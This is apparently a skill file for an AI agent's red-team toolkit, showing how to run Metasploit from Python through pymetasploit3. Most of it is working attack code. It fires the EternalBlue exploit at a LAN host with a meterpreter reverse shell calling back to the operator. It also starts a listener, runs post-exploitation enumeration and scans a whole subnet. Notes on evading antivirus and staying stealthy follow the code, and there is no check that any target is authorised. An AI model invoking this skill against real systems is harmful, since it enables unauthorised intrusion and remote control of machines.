---
name: "metasploit-api"
description: "Drive Metasploit Framework programmatically via pymetasploit3 Python API for automated exploit and session control."
tags: ["red-team", "exploitation", "c2", "automation"]
---
# metasploit-api
Python API wrapper for Metasploit Framework's MSGRPC service — enables scripted exploit execution, session management, and post-exploitation automation without the msfconsole UI.

## When to use
- "Automate Metasploit" / "script exploits" / "run MSF from Python"
- Automating multi-step exploit chains
- Integrating Metasploit into custom tooling or pipelines
- Managing multiple sessions programmatically
- Running post modules across many hosts

## Prerequisites
- pymetasploit3: `pip install pymetasploit3` (available in hermes offline wheels)
- Metasploit Framework must be running with MSGRPC enabled
- msfconsole or msfrpcd must be started first (see Core commands)
- msfconsole path (if installed): `msfconsole` or via Kali/WSL
- ⚠️ Metasploit exploits trigger AV/EDR — stage payloads carefully
- MSGRPC listens on 127.0.0.1:55553 by default

## Core commands

```python
# --- INSTALL ---
# pip install pymetasploit3
# (offline: pip install D:\GoBag\09_SOFTWARE\Security_Tools\hermes\wheels\pymetasploit3-*.whl)

# --- START MSGRPC FROM MSFCONSOLE ---
# msfconsole -q -x "load msgrpc Pass=password123 ServerPort=55553 SSL=false"
# OR from shell:
# msfrpcd -P password123 -p 55553 -S -a 127.0.0.1

# --- PYTHON API USAGE ---

from pymetasploit3.msfrpc import MsfRpcClient

# Connect to MSF RPC
client = MsfRpcClient('password123', server='127.0.0.1', port=55553, ssl=False)

# List all modules
exploits = client.modules.exploits
payloads = client.modules.payloads
posts = client.modules.post
auxiliaries = client.modules.auxiliary

# --- RUN EXPLOIT ---

# Select exploit
exploit = client.modules.use('exploit', 'windows/smb/ms17_010_eternalblue')

# Set options
exploit['RHOSTS'] = '192.168.1.100'
exploit['LHOST'] = '192.168.1.50'
exploit['LPORT'] = 4444

# Select payload
payload = client.modules.use('payload', 'windows/x64/meterpreter/reverse_tcp')
payload['LHOST'] = '192.168.1.50'
payload['LPORT'] = 4444

# Run exploit
job_id = exploit.execute(payload=payload)
print(f"Job ID: {job_id}")

# --- SESSION MANAGEMENT ---

# List active sessions
sessions = client.sessions.list
for sid, info in sessions.items():
    print(f"Session {sid}: {info['target_host']} {info['username']}")

# Interact with meterpreter session
shell = client.sessions.session(session_id)
shell.write('sysinfo\n')
import time; time.sleep(2)
output = shell.read()
print(output)

# Run post module on session
post = client.modules.use('post', 'windows/gather/enum_logged_on_users')
post['SESSION'] = session_id
post.execute()

# --- AUXILIARY MODULES ---

# Port scan
scanner = client.modules.use('auxiliary', 'scanner/portscan/tcp')
scanner['RHOSTS'] = '192.168.1.0/24'
scanner['PORTS'] = '22,80,443,445,3389'
scanner['THREADS'] = 10
scanner.execute()

# SMB version scan
smb = client.modules.use('auxiliary', 'scanner/smb/smb_version')
smb['RHOSTS'] = '192.168.1.0/24'
smb.execute()

# --- CONSOLE API (run raw msfconsole commands) ---

console_id = client.consoles.console().cid
client.consoles.console(console_id).write('use exploit/multi/handler\n')
client.consoles.console(console_id).write('set PAYLOAD windows/x64/meterpreter/reverse_tcp\n')
client.consoles.console(console_id).write('set LHOST 0.0.0.0\n')
client.consoles.console(console_id).write('set LPORT 4444\n')
client.consoles.console(console_id).write('run -j\n')
import time; time.sleep(3)
output = client.consoles.console(console_id).read()
print(output['data'])
```

## GoBag offline path
- pymetasploit3 wheels: check hermes offline package
- Metasploit itself: install via Kali/WSL or from https://metasploit.com

## OPSEC notes
- MSGRPC service binds to 127.0.0.1 by default — do not expose externally
- Use `ssl=True` with a cert for MSGRPC to prevent local sniffing
- Meterpreter payloads are heavily signatured — use custom encoders or stageless payloads
- Exploit execution generates significant noise — configure for stealth engagements
- Monitor `client.jobs.list` to clean up hanging jobs
- Always set `ExitOnSession false` when running handler for multiple callbacks

## Keychain keys needed
- None (MSGRPC password is local — set it yourself)

## Related skills
- sliver-c2
- netcat-shell
- peass-privesc
- impacket-suite
